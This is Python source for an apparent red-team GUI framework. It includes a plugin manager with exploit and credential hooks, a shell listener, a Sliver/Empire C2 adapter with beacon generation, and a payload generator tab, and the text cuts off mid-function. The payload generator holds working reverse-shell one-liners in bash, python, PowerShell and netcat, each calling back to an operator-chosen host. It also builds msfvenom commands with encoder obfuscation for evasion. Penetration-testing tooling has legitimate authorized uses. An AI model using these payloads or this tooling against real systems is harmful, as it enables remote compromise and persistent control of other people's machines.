#!/usr/bin/env python3
"""
R3D_OPS v11.0 — Advanced Plugin Edition
Senior Red Team Framework · Desktop Interface

Usage:
    python3 r3d_ops_gui_v11.py

Requires:
    Python 3.9+, tkinter (bundled with Python)
    Backend: r3d_ops_v10.py in the same directory.
    For demo/testing: copy r3d_ops_v10_stub.py → r3d_ops_v10.py

Optional pip packages:
    customtkinter  msfrpc  psutil  weasyprint  tkinterdnd2

** For authorized penetration-testing engagements only. **
"""

# ── stdlib ───────────────────────────────────────────────────────────────────
import sys, os, json, re, threading, queue, time, importlib.util
import csv, io, urllib.parse, subprocess, socket, tempfile, struct
from pathlib import Path
from datetime import datetime
from typing import Optional, List, Dict, Any, Callable, Tuple
from dataclasses import dataclass, field, asdict

# ── GUI ──────────────────────────────────────────────────────────────────────
import tkinter as tk
from tkinter import ttk, filedialog, messagebox, scrolledtext

# ── optional GUI extras ──────────────────────────────────────────────────────
try:
    from tkinterdnd2 import TkinterDnD, DND_FILES
    USE_DND = True
except ImportError:
    USE_DND = False

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  BACKEND LOADER                                                          ║
# ╚══════════════════════════════════════════════════════════════════════════╝

def _load_backend():
    here = Path(__file__).parent
    for name in ("r3d_ops_v10.py", "r3d_ops_v9_final.py"):
        p = here / name
        if p.exists():
            spec = importlib.util.spec_from_file_location("be", p)
            mod  = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(mod)
            return mod
    raise FileNotFoundError(
        "Backend not found. Copy r3d_ops_v10_stub.py → r3d_ops_v10.py to run in demo mode.")

try:
    be = _load_backend()
except FileNotFoundError as _be_err:
    print(f"[!] {_be_err}")
    sys.exit(1)

# optional backend flags
HAS_PLAYBOOK  = hasattr(be, "PlaybookRunner")
HAS_DB        = hasattr(be, "DB")
HAS_DISCOVER  = hasattr(be, "NetworkDiscovery")
HAS_EVASION   = hasattr(be, "EVASION")
HAS_TOTP      = hasattr(be, "TOTPAuth")
HAS_SHODAN    = getattr(be, "HAS_SHODAN", False)

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  COLOUR SCHEME & FONTS                                                   ║
# ╚══════════════════════════════════════════════════════════════════════════╝

C: Dict[str, str] = {
    "bg":      "#0d1117",
    "panel":   "#161b22",
    "border":  "#30363d",
    "text":    "#e6edf3",
    "dim":     "#8b949e",
    "muted":   "#484f58",
    "green":   "#3fb950",
    "cyan":    "#79c0ff",
    "amber":   "#e3b341",
    "red":     "#f85149",
    "purple":  "#d2a8ff",
    "blue":    "#388bfd",
    "orange":  "#ffa657",
}

FH  = ("Segoe UI", 11, "bold")
FM  = ("Segoe UI", 10)
FMS = ("Courier New", 9)
FSM = ("Segoe UI", 9)

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  WIDGET SHORTHAND HELPERS                                                ║
# ╚══════════════════════════════════════════════════════════════════════════╝

def _f(parent, **kw)  -> tk.Frame:
    return tk.Frame(parent, bg=kw.pop("bg", C["panel"]), **kw)

def _l(parent, text="", color=None, font=None, **kw) -> tk.Label:
    return tk.Label(parent, text=text,
                    bg=kw.pop("bg", C["panel"]),
                    fg=color or C["text"],
                    font=font or FM, **kw)

def _e(parent, width=200, show=None, **kw) -> tk.Entry:
    e = tk.Entry(parent, bg=C["bg"], fg=C["text"],
                 insertbackground=C["text"],
                 relief="flat", font=FM,
                 highlightbackground=C["border"],
                 highlightthickness=1,
                 width=width // 8, **kw)
    if show:
        e.config(show=show)
    return e

def _b(parent, text, cmd=None, w=12, color=None, **kw) -> tk.Button:
    return tk.Button(parent, text=text,
                     bg=color or C["border"],
                     fg=C["text"],
                     activebackground=C["muted"],
                     activeforeground=C["text"],
                     relief="flat", cursor="hand2",
                     font=FM, width=w,
                     command=cmd, **kw)

def _sep(parent) -> ttk.Separator:
    s = ttk.Separator(parent, orient="horizontal")
    return s

def _stree(parent, columns: Tuple[str, ...],
           h: int = 10) -> Tuple[tk.Frame, ttk.Treeview]:
    f   = _f(parent)
    vsb = ttk.Scrollbar(f, orient="vertical")
    hsb = ttk.Scrollbar(f, orient="horizontal")
    tv  = ttk.Treeview(f, columns=columns, show="headings",
                       height=h, yscrollcommand=vsb.set,
                       xscrollcommand=hsb.set)
    vsb.config(command=tv.yview)
    hsb.config(command=tv.xview)
    for col in columns:
        tv.heading(col, text=col)
        tv.column(col, width=100, anchor="w")
    tv.grid(row=0, column=0, sticky="nsew")
    vsb.grid(row=0, column=1, sticky="ns")
    hsb.grid(row=1, column=0, sticky="ew")
    f.rowconfigure(0, weight=1)
    f.columnconfigure(0, weight=1)
    return f, tv

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  PLUGIN MANAGER                                                          ║
# ╚══════════════════════════════════════════════════════════════════════════╝

@dataclass
class PluginInfo:
    name:     str
    path:     Path
    metadata: Dict[str, Any] = field(default_factory=dict)
    module:   Any            = None
    enabled:  bool           = True

class PluginManager:
    HOOKS = ("pre_scan","post_scan","pre_exploit","post_exploit",
             "new_finding","new_credential","new_shell")

    def __init__(self, plugins_dir: Path):
        self.plugins_dir: Path              = plugins_dir
        self.plugins:     Dict[str, PluginInfo] = {}
        self.hooks:       Dict[str, List[Callable]] = {h: [] for h in self.HOOKS}

    def load_all(self):
        self.plugins.clear()
        self.hooks = {h: [] for h in self.HOOKS}
        self.plugins_dir.mkdir(parents=True, exist_ok=True)
        for py in sorted(self.plugins_dir.glob("*.py")):
            self._load_one(py)

    def _load_one(self, path: Path):
        try:
            spec = importlib.util.spec_from_file_location(path.stem, path)
            mod  = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(mod)
            meta = mod.register() if hasattr(mod, "register") else {"name": path.stem}
            pi   = PluginInfo(name=meta.get("name", path.stem),
                              path=path, metadata=meta, module=mod)
            self.plugins[pi.name] = pi
            for hook in self.HOOKS:
                fn = getattr(mod, hook, None)
                if callable(fn):
                    self.hooks[hook].append(fn)
        except Exception as exc:
            print(f"[plugin] load error {path.name}: {exc}")

    def run_hook(self, hook: str, *args, **kwargs):
        for fn in self.hooks.get(hook, []):
            try:
                fn(*args, **kwargs)
            except Exception as exc:
                print(f"[plugin] hook {hook} error: {exc}")

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  LISTENER MANAGER                                                        ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class _TCPListener:
    def __init__(self, host: str, port: int, on_connect: Callable):
        self._host = host
        self._port = port
        self._cb   = on_connect
        self._srv: Optional[socket.socket] = None
        self._alive = threading.Event()

    def start(self):
        self._srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._srv.bind((self._host, self._port))
        self._srv.listen(5)
        self._alive.set()
        threading.Thread(target=self._accept, daemon=True).start()

    def _accept(self):
        while self._alive.is_set():
            try:
                self._srv.settimeout(1.0)
                conn, addr = self._srv.accept()
                threading.Thread(target=self._cb,
                                 args=(conn, addr), daemon=True).start()
            except socket.timeout:
                continue
            except Exception:
                break

    def stop(self):
        self._alive.clear()
        try:
            self._srv.close()
        except Exception:
            pass

class ListenerManager:
    def __init__(self):
        self._listeners: List[_TCPListener] = []

    def create_listener(self, ltype: str, host: str,
                        port: int, on_connect: Callable) -> _TCPListener:
        lis = _TCPListener(host, port, on_connect)
        lis.start()
        self._listeners.append(lis)
        return lis

    def stop_all(self):
        for lis in self._listeners:
            lis.stop()
        self._listeners.clear()

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  C2 CLIENT                                                               ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class C2Client:
    """Thin adapter around Sliver / Empire / stub C2 frameworks."""
    def __init__(self, framework: str, config: Dict[str, Any]):
        self.framework = framework
        self.config    = config
        self._client   = None

    def connect(self) -> bool:
        try:
            if self.framework == "sliver":
                import sliver  # type: ignore
                cfg = sliver.SliverClientConfig(
                    operator   = self.config.get("user", "operator"),
                    lhost      = self.config.get("url", ""),
                    lport      = int(self.config.get("port", 31337)),
                    ca_certificate     = "",
                    certificate        = "",
                    private_key        = "",
                    token              = self.config.get("token", ""),
                )
                self._client = sliver.SliverClient(cfg)
            elif self.framework == "empire":
                import requests  # type: ignore
                self._client = self.config   # reuse config dict
            else:
                self._client = {}            # stub
            return True
        except Exception as exc:
            print(f"[C2] connect error: {exc}")
            return False

    def generate_beacon(self, lhost: str, lport: int) -> Optional[bytes]:
        try:
            if self.framework == "sliver" and self._client:
                import asyncio
                loop = asyncio.new_event_loop()
                beacon = loop.run_until_complete(
                    self._client.generate_beacon(lhost=lhost, lport=lport))
                return beacon
        except Exception as exc:
            print(f"[C2] beacon error: {exc}")
        return None     # stub — no real bytes without a live C2

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  PAYLOAD GENERATOR                                                       ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class PayloadGenerator:
    QUICK: Dict[str, str] = {
        "bash_tcp":  'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1',
        "python_pty": (
            "python3 -c \"import socket,subprocess,os;"
            "s=socket.socket();s.connect(('{lhost}',{lport}));"
            "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);"
            "os.dup2(s.fileno(),2);"
            "subprocess.call(['/bin/bash','-i'])\""),
        "powershell": (
            "$c=New-Object Net.Sockets.TCPClient('{lhost}',{lport});"
            "$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};"
            "while(($n=$s.Read($b,0,$b.Length))-ne 0){{"
            "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$n);"
            "$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';"
            "$rb=[text.encoding]::ASCII.GetBytes($sb2);$s.Write($rb,0,$rb.Length);"
            "$s.Flush()}}; $c.Close()"),
        "nc_mkfifo": (
            'rm /tmp/f;mkfifo /tmp/f;'
            'cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f'),
    }

    @staticmethod
    def render(template: str, lhost: str, lport: int) -> str:
        return template.format(lhost=lhost, lport=lport)

    @staticmethod
    def build_msfvenom(lhost: str, lport: int, payload: str,
                       fmt: str, arch: str, extra: str = "") -> str:
        cmd = (f"msfvenom -p {payload} LHOST={lhost} LPORT={lport} "
               f"-f {fmt} -a {arch}")
        if extra:
            cmd += f" {extra}"
        return cmd

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  SEVERITY CHART (canvas bar chart)                                       ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class SeverityChart(tk.Canvas):
    _COLORS = {
        "critical": C["red"],
        "high":     C["orange"],
        "medium":   C["amber"],
        "low":      C["green"],
        "info":     C["cyan"],
    }

    def __init__(self, parent, **kw):
        super().__init__(parent,
                         bg=C["panel"], highlightthickness=0,
                         width=kw.pop("width", 300),
                         height=kw.pop("height", 120), **kw)
        self._counts: Dict[str, int] = {}

    def update_data(self, findings: List[Dict]):
        self._counts = {s: 0 for s in self._COLORS}
        for f in findings:
            sev = f.get("severity", "info").lower()
            if sev in self._counts:
                self._counts[sev] += 1
        self._draw()

    def _draw(self):
        self.delete("all")
        total  = max(sum(self._counts.values()), 1)
        w, h   = self.winfo_width() or 300, self.winfo_height() or 120
        labels = list(self._COLORS.keys())
        bw     = (w - 20) // len(labels)
        max_h  = h - 30
        for i, sev in enumerate(labels):
            cnt   = self._counts.get(sev, 0)
            bh    = max(4, int(cnt / total * max_h))
            x0    = 10 + i * bw + 4
            x1    = x0 + bw - 8
            y0    = h - 20 - bh
            y1    = h - 20
            color = self._COLORS[sev]
            self.create_rectangle(x0, y0, x1, y1, fill=color, outline="")
            self.create_text(x0 + (bw - 8) // 2, h - 10,
                             text=str(cnt), fill=C["text"], font=("Segoe UI", 8))
            self.create_text(x0 + (bw - 8) // 2, y0 - 6,
                             text=sev[:3].upper(), fill=color,
                             font=("Segoe UI", 7))

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  TREND CHART (canvas sparkline)                                          ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class TrendChart(tk.Canvas):
    def __init__(self, parent, **kw):
        super().__init__(parent,
                         bg=C["panel"], highlightthickness=0,
                         width=kw.pop("width", 300),
                         height=kw.pop("height", 80), **kw)
        self._series: List[int] = []

    def push(self, value: int):
        self._series.append(value)
        if len(self._series) > 40:
            self._series.pop(0)
        self._draw()

    def _draw(self):
        self.delete("all")
        if len(self._series) < 2:
            return
        w, h  = self.winfo_width() or 300, self.winfo_height() or 80
        mx    = max(self._series) or 1
        pts   = []
        for i, v in enumerate(self._series):
            x = int(i / (len(self._series) - 1) * (w - 10)) + 5
            y = int((1 - v / mx) * (h - 16)) + 8
            pts.extend([x, y])
        if len(pts) >= 4:
            self.create_line(*pts, fill=C["cyan"], width=2, smooth=True)

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  CONFIG PANEL                                                            ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class ConfigPanel(tk.Frame):
    _DEFAULTS: Dict[str, Any] = {
        "rps":        2,
        "timeout":    30,
        "max_depth":  3,
        "lhost":      "",
        "lport":      4444,
        "scope":      "",
        "suppress":   "",
        "proxy":      "",
        "basic_auth": "",
        "bearer":     "",
        "wordlist":   "",
        "webhook":    "",
        "evasion":    "stealth",
        "verify_ssl": True,
        "debug_log":  False,
    }

    def __init__(self, parent):
        super().__init__(parent, bg=C["panel"])
        self._vars: Dict[str, tk.Variable] = {}
        self._build()

    # ── build ──────────────────────────────────────────────────────────────
    def _build(self):
        _l(self, "SESSION CONFIG", color=C["cyan"], font=FH).grid(
            row=0, column=0, columnspan=4, sticky="w", padx=8, pady=6)

        fields: List[Tuple] = [
            ("rps",        "Req/s",      "int",   1),
            ("timeout",    "Timeout(s)", "int",   1),
            ("max_depth",  "Max depth",  "int",   1),
            ("lhost",      "LHOST",      "str",   1),
            ("lport",      "LPORT",      "int",   2),
            ("scope",      "Scope CIDR", "str",   2),
            ("suppress",   "Suppress",   "str",   2),
            ("proxy",      "Proxy",      "str",   2),
            ("basic_auth", "Basic auth", "str",   3),
            ("bearer",     "Bearer",     "str",   3),
            ("wordlist",   "Wordlist",   "path",  3),
            ("webhook",    "Webhook",    "str",   3),
            ("evasion",    "Evasion",    "combo", 4),
        ]
        bools: List[Tuple] = [
            ("verify_ssl", "Verify SSL"),
            ("debug_log",  "Debug log"),
        ]

        row = 1
        for key, label, ftype, _ in fields:
            _l(self, label+":", color=C["dim"], font=FSM).grid(
                row=row, column=0, sticky="w", padx=(12, 4), pady=2)
            if ftype == "int":
                v = tk.IntVar(value=self._DEFAULTS[key])
                e = tk.Spinbox(self, from_=0, to=9999,
                               textvariable=v, width=8,
                               bg=C["bg"], fg=C["text"],
                               buttonbackground=C["border"],
                               relief="flat", font=FM)
            elif ftype == "combo":
                v = tk.StringVar(value=self._DEFAULTS[key])
                e = ttk.Combobox(self, textvariable=v,
                                 values=["stealth","aggressive","custom"],
                                 width=14, font=FM)
            elif ftype == "path":
                v = tk.StringVar(value=self._DEFAULTS[key])
                fr = _f(self)
                e2 = tk.Entry(fr, textvariable=v, bg=C["bg"], fg=C["text"],
                              insertbackground=C["text"], relief="flat",
                              font=FM, width=22)
                e2.pack(side="left")
                _b(fr, "…", cmd=lambda k=key: self._browse(k),
                   w=2).pack(side="left", padx=2)
                fr.grid(row=row, column=1, columnspan=3, sticky="ew",
                        padx=4, pady=2)
                self._vars[key] = v
                row += 1
                continue
            else:
                v = tk.StringVar(value=self._DEFAULTS[key])
                e = tk.Entry(self, textvariable=v,
                             bg=C["bg"], fg=C["text"],
                             insertbackground=C["text"],
                             relief="flat", font=FM, width=26)
            e.grid(row=row, column=1, columnspan=3, sticky="ew",
                   padx=4, pady=2)
            self._vars[key] = v
            row += 1

        for key, label in bools:
            v = tk.BooleanVar(value=self._DEFAULTS[key])
            tk.Checkbutton(self, text=label, variable=v,
                           bg=C["panel"], fg=C["text"],
                           selectcolor=C["bg"],
                           activebackground=C["panel"],
                           font=FSM).grid(
                row=row, column=0, columnspan=2,
                sticky="w", padx=12, pady=2)
            self._vars[key] = v
            row += 1

        btn_row = _f(self)
        btn_row.grid(row=row, column=0, columnspan=4,
                     sticky="ew", padx=8, pady=8)
        _b(btn_row, "Apply",   cmd=self._apply,        w=10,
           color=C["green"]).pack(side="left", padx=4)
        _b(btn_row, "Save…",   cmd=self._save_profile, w=10).pack(
            side="left", padx=4)
        _b(btn_row, "Load…",   cmd=self._load_profile, w=10).pack(
            side="left", padx=4)
        _b(btn_row, "Reset",   cmd=self._reset,        w=8,
           color=C["muted"]).pack(side="left", padx=4)

        self.columnconfigure(1, weight=1)

    # ── internals ──────────────────────────────────────────────────────────
    def _browse(self, key: str):
        path = filedialog.askopenfilename()
        if path:
            self._vars[key].set(path)

    def get_config(self) -> Dict[str, Any]:
        out: Dict[str, Any] = {}
        for k, v in self._vars.items():
            try:
                out[k] = v.get()
            except Exception:
                out[k] = self._DEFAULTS.get(k, "")
        return out

    def _apply(self):
        cfg = self.get_config()
        app = self._find_app()
        if app:
            app._apply_session(cfg)

    def _find_app(self) -> Optional["R3DApp"]:
        w = self.winfo_toplevel()
        return getattr(w, "_app", None)

    def _reset(self):
        for k, v in self._vars.items():
            try:
                v.set(self._DEFAULTS[k])
            except Exception:
                pass

    def _save_profile(self):
        path = filedialog.asksaveasfilename(
            defaultextension=".json",
            filetypes=[("JSON", "*.json")])
        if path:
            Path(path).write_text(
                json.dumps(self.get_config(), indent=2))

    def _load_profile(self):
        path = filedialog.askopenfilename(
            filetypes=[("JSON", "*.json")])
        if not path:
            return
        try:
            cfg = json.loads(Path(path).read_text())
            for k, v in cfg.items():
                if k in self._vars:
                    try:
                        self._vars[k].set(v)
                    except Exception:
                        pass
        except Exception as exc:
            messagebox.showerror("Load profile", str(exc))

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  FINDINGS TAB                                                            ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class FindingsTab(tk.Frame):
    _SEV_COLORS = {
        "critical": C["red"],
        "high":     C["orange"],
        "medium":   C["amber"],
        "low":      C["green"],
        "info":     C["cyan"],
    }

    def __init__(self, parent):
        super().__init__(parent, bg=C["panel"])
        self._all: List[Dict] = []
        self._build()

    def _build(self):
        # toolbar
        tb = _f(self); tb.pack(fill="x", padx=8, pady=6)
        _l(tb, "FINDINGS", color=C["cyan"], font=FH).pack(side="left")
        _l(tb, "  Filter:", color=C["dim"], font=FSM).pack(side="left", padx=(20, 2))
        self._filt = tk.StringVar()
        self._filt.trace_add("write", lambda *_: self._apply_filter())
        e = tk.Entry(tb, textvariable=self._filt, bg=C["bg"],
                     fg=C["text"], insertbackground=C["text"],
                     relief="flat", font=FM, width=20)
        e.pack(side="left", padx=4)
        _l(tb, "Severity:", color=C["dim"], font=FSM).pack(side="left", padx=(10, 2))
        self._sev_filter = ttk.Combobox(
            tb, values=["all","critical","high","medium","low","info"], width=10)
        self._sev_filter.set("all")
        self._sev_filter.bind("<<ComboboxSelected>>",
                              lambda _: self._apply_filter())
        self._sev_filter.pack(side="left", padx=4)
        _b(tb, "Export CSV", cmd=self._export_csv, w=12).pack(
            side="right", padx=4)
        _b(tb, "Copy",       cmd=self._copy_sel,   w=8 ).pack(
            side="right", padx=2)

        # chart row
        cr = _f(self); cr.pack(fill="x", padx=8, pady=2)
        self.chart = SeverityChart(cr, width=340, height=90)
        self.chart.pack(side="left")
        self.trend = TrendChart(cr, width=220, height=90)
        self.trend.pack(side="left", padx=12)

        # table
        cols = ("ID", "Severity", "Type", "URL / Host",
                "Payload", "Description", "Timestamp")
        frm, self._tv = _stree(self, cols, h=12)
        frm.pack(fill="both", expand=True, padx=8, pady=4)
        widths = (50, 70, 90, 200, 160, 260, 140)
        for col, w in zip(cols, widths):
            self._tv.column(col, width=w)
        self._tv.bind("<Double-1>", self._detail)

        # detail pane
        self._detail_box = scrolledtext.ScrolledText(
            self, height=5, bg=C["bg"], fg=C["dim"],
            font=FMS, state="disabled", relief="flat",
            highlightbackground=C["border"], highlightthickness=1)
        self._detail_box.pack(fill="x", padx=8, pady=(0, 6))

    def load(self, findings: List[Dict]):
        self._all = findings
        self._apply_filter()
        self.chart.update_data(findings)
        self.trend.push(len(findings))

    def _apply_filter(self):
        self._tv.delete(*self._tv.get_children())
        kw  = self._filt.get().lower()
        sev = self._sev_filter.get()
        for f in self._all:
            f_sev = f.get("severity", "info").lower()
            if sev != "all" and f_sev != sev:
                continue
            row = (f.get("id",""),
                   f_sev.upper(),
                   f.get("type",""),
                   f.get("url", f.get("host","")),
                   f.get("payload",""),
                   f.get("description",""),
                   f.get("timestamp",""))
            if kw and not any(kw in str(v).lower() for v in row):
                continue
            iid = self._tv.insert("", "end", values=row)
            color = self._SEV_COLORS.get(f_sev, C["text"])
            self._tv.tag_configure(f_sev, foreground=color)
            self._tv.item(iid, tags=(f_sev,))

    def _detail(self, _=None):
        sel = self._tv.selection()
        if not sel:
            return
        vals = self._tv.item(sel[0])["values"]
        text = "\n".join(f"{c}: {v}" for c, v in
                         zip(("ID","Severity","Type","URL","Payload",
                              "Description","Timestamp"), vals))
        self._detail_box.config(state="normal")
        self._detail_box.delete("1.0", "end")
        self._detail_box.insert("end", text)
        self._detail_box.config(state="disabled")

    def _copy_sel(self):
        sel = self._tv.selection()
        if not sel:
            return
        vals = self._tv.item(sel[0])["values"]
        self.clipboard_clear()
        self.clipboard_append("\t".join(str(v) for v in vals))

    def _export_csv(self):
        path = filedialog.asksaveasfilename(
            defaultextension=".csv",
            filetypes=[("CSV", "*.csv")])
        if not path:
            return
        with open(path, "w", newline="", encoding="utf-8") as fh:
            w = csv.writer(fh)
            w.writerow(["ID","Severity","Type","URL","Payload",
                        "Description","Timestamp"])
            for row in self._all:
                w.writerow([row.get(k,"") for k in
                            ("id","severity","type","url",
                             "payload","description","timestamp")])
        messagebox.showinfo("Export", f"Saved → {path}")

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  PAYLOAD GENERATOR TAB                                                   ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class PayloadGeneratorTab(tk.Frame):
    _MSF_PAYLOADS = [
        "linux/x64/meterpreter/reverse_tcp",
        "linux/x64/meterpreter/reverse_https",
        "linux/x64/shell_reverse_tcp",
        "windows/x64/meterpreter/reverse_tcp",
        "windows/x64/meterpreter/reverse_https",
        "windows/x64/shell_reverse_tcp",
        "osx/x64/meterpreter_reverse_tcp",
    ]
    _FORMATS   = ["elf","exe","raw","python","bash","powershell","dll","macho"]
    _ARCHES    = ["x64","x86","arm","aarch64"]

    def __init__(self, parent, app: "R3DApp"):
        super().__init__(parent, bg=C["panel"])
        self._app = app
        self._build()

    def _build(self):
        _l(self, "PAYLOAD GENERATOR", color=C["cyan"],
           font=FH).pack(anchor="w", padx=8, pady=6)
        _sep(self).pack(fill="x", padx=8)

        # ── LHOST / LPORT ──────────────────────────────────────────────────
        cr = _f(self); cr.pack(fill="x", padx=8, pady=6)
        _l(cr, "LHOST:").pack(side="left")
        self._lhost = _e(cr, width=160)
        self._lhost.pack(side="left", padx=4)
        _l(cr, "LPORT:").pack(side="left")
        self._lport = _e(cr, width=60)
        self._lport.insert(0, "4444")
        self._lport.pack(side="left", padx=4)
        _l(cr, "Platform:").pack(side="left")
        self._plat = ttk.Combobox(
            cr, values=["linux","windows","macos","php","python"],
            width=10)
        self._plat.set("linux")
        self._plat.pack(side="left", padx=4)
        _l(cr, "Type:").pack(side="left")
        self._ptype = ttk.Combobox(
            cr, values=["reverse_tcp","reverse_https","bind_tcp"],
            width=14)
        self._ptype.set("reverse_tcp")
        self._ptype.pack(side="left", padx=4)

        # ── options ────────────────────────────────────────────────────────
        or_ = _f(self); or_.pack(fill="x", padx=8, pady=4)
        self._staged   = tk.BooleanVar(value=False)
        self._obfusc   = tk.BooleanVar(value=False)
        tk.Checkbutton(or_, text="Staged", variable=self._staged,
                       bg=C["panel"], fg=C["text"],
                       selectcolor=C["bg"],
                       activebackground=C["panel"],
                       font=FSM).pack(side="left", padx=4)
        tk.Checkbutton(or_, text="Obfuscate (msfvenom -e)",
                       variable=self._obfusc,
                       bg=C["panel"], fg=C["text"],
                       selectcolor=C["bg"],
                       activebackground=C["panel"],
                       font=FSM).pack(side="left", padx=4)

        # ── quick picks ────────────────────────────────────────────────────
        _sep(self).pack(fill="x", padx=8, pady=4)
        _l(self, "Quick-pick:", color=C["dim"],
           font=FSM).pack(anchor="w", padx=8)
        qr = _f(self); qr.pack(fill="x", padx=8, pady=4)
        for name in PayloadGenerator.QUICK:
            _b(qr, name.replace("_"," "),
               cmd=lambda n=name: self._quick(n),
               w=14, color=C["muted"]).pack(side="left", padx=3)

        # ── msfvenom section ───────────────────────────────────────────────
        _sep(self).pack(fill="x", padx=8, pady=4)
        mr = _f(self); mr.pack(fill="x", padx=8, pady=4)
        _l(mr, "MSF Payload:").pack(side="left")
        self._msf_pay = ttk.Combobox(mr, values=self._MSF_PAYLOADS, width=38)
        self._msf_pay.set(self._MSF_PAYLOADS[0])
        self._msf_pay.pack(side="left", padx=4)
        _l(mr, "Format:").pack(side="left")
        self._msf_fmt = ttk.Combobox(mr, values=self._FORMATS, width=10)
        self._msf_fmt.set("elf")
        self._msf_fmt.pack(side="left", padx=4)
        _l(mr, "Arch:").pack(side="left")
        self._msf_arch = ttk.Combobox(mr, values=self._ARCHES, width=8)
        self._msf_arch.set("x64")
        self._msf_arch.pack(side="left", padx=4)
        _b(mr, "Build cmd", cmd=self._build_msf,
           w=12, color=C["amber"]).pack(side="left", padx=6)

        # ── output ────────────────────────────────────────────────────────
        _sep(self).pack(fill="x", padx=8, pady=4)
        _l(self, "Output:", color=C["dim"],
           font=FSM).pack(anchor="w", padx=8)
        self._out = scrolledtext.ScrolledText(
            self, height=9, bg=C["bg"], fg=C["green"],
            font=FMS, relief="flat",
            highlightbackground=C["border"], highlightthickness=1)
        self._out.pack(fill="both", expand=True, padx=8, pady=4)

        br = _f(self); br.pack(fill="x", padx=8, pady=4)
        _b(br, "Copy",      cmd=self._copy,      w=10,
           color=C["cyan"]).pack(side="left", padx=4)
        _b(br, "Save…",     cmd=self._save,      w=10).pack(
            side="left", padx=4)
        _b(br, "Clear",     cmd=self._clear,     w=8,
           color=C["muted"]).pack(side="left", padx=4)

    # ── helpers ────────────────────────────────────────────────────────────
    def _lh_lp(self) -> Tuple[str, int]:
        lhost = self._lhost.get().strip()
        try:
            lport = int(self._lport.get())
        except ValueError:
            lport = 4444
        return lhost, lport

    def _show(self, text: str):
        self._out.delete("1.0", "end")
        self._out.insert("end", text)

    def _quick(self, name: str):
        lh, lp = self._lh_lp()
        if not lh:
            messagebox.showwarning("Payload", "Set LHOST first"); return
        tpl = PayloadGenerator.QUICK[name]
        self._show(PayloadGenerator.render(tpl, lh, lp))

    def _build_msf(self):
        lh, lp = self._lh_lp()
        if not lh:
            messagebox.showwarning("Payload", "Set LHOST first"); return
        extra = "-e x86/shikata_ga_nai -i 3" if self._obfusc.get() else ""
        cmd = PayloadGenerator.build_msfvenom(
            lh, lp,
            self._msf_pay.get(),
            self._msf_fmt.get(),
            self._msf_arch.get(),
            extra)
        self._show(cmd)

    def _copy(self):
        txt = self._out.get("1.0", "end").strip()
        if txt:
            self.clipboard_clear()
            self.clipboard_append(txt)

    def _save(self):
        path = filedialog.asksaveasfilename(
            defaultextension=".txt",
            filetypes=[("Text","*.txt"),("Shell","*.sh"),("All","*")])
        if path:
            Path(path).write_text(
                self._out.get("1.0","end"), encoding="utf-8")

    def _clear(self):
        self._out.delete("1.0", "end")

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  CONSOLE PANE                                                            ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class ConsolePane(tk.Frame):
    def __init__(self, parent, **kw):
        super().__init__(parent, bg=C["bg"], **kw)
        self._build()

    def _build(self):
        tb = _f(self, bg=C["bg"]); tb.pack(fill="x")
        _l(tb, "CONSOLE", color=C["cyan"],
           font=FH, bg=C["bg"]).pack(side="left", padx=8, pady=4)
        _b(tb, "Clear", cmd=self._clear,
           w=8, color=C["muted"]).pack(side="right", padx=6)
        _b(tb, "Save log…", cmd=self._save,
           w=10).pack(side="right", padx=4)

        self._txt = scrolledtext.ScrolledText(
            self, bg=C["bg"], fg=C["green"],
            font=FMS, state="disabled", relief="flat")
        self._txt.pack(fill="both", expand=True)
        self._txt.tag_config("err",  foreground=C["red"])
        self._txt.tag_config("warn", foreground=C["amber"])
        self._txt.tag_config("info", foreground=C["cyan"])
        self._txt.tag_config("ok",   foreground=C["green"])

    def log(self, msg: str):
        tag = ("err"  if "[!]" in msg else
               "warn" if "[~]" in msg else
               "info" if "[*]" in msg else
               "ok"   if "[+]" in msg else "")
        ts = datetime.now().strftime("%H:%M:%S")
        self._txt.config(state="normal")
        self._txt.insert("end", f"[{ts}] {msg}\n", tag)
        self._txt.see("end")
        self._txt.config(state="disabled")

    def _clear(self):
        self._txt.config(state="normal")
        self._txt.delete("1.0", "end")
        self._txt.config(state="disabled")

    def _save(self):
        path = filedialog.asksaveasfilename(
            defaultextension=".log",
            filetypes=[("Log","*.log"),("Text","*.txt")])
        if path:
            Path(path).write_text(
                self._txt.get("1.0","end"), encoding="utf-8")

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  STATUS BAR                                                              ║
# ╚══════════════════════════════════════════════════════════════════════════╝

class StatusBar(tk.Frame):
    def __init__(self, parent):
        super().__init__(parent, bg=C["border"], height=22)
        self.pack_propagate(False)
        self._status = _l(self, "Ready", color=C["dim"],
                          font=FSM, bg=C["border"])
        self._status.pack(side="left", padx=8)
        self._caps = _l(self, "", color=C["muted"],
                        font=FSM, bg=C["border"])
        self._caps.pack(side="right", padx=8)

    def set(self, msg: str, color: Optional[str] = None):
        self._status.config(text=msg,
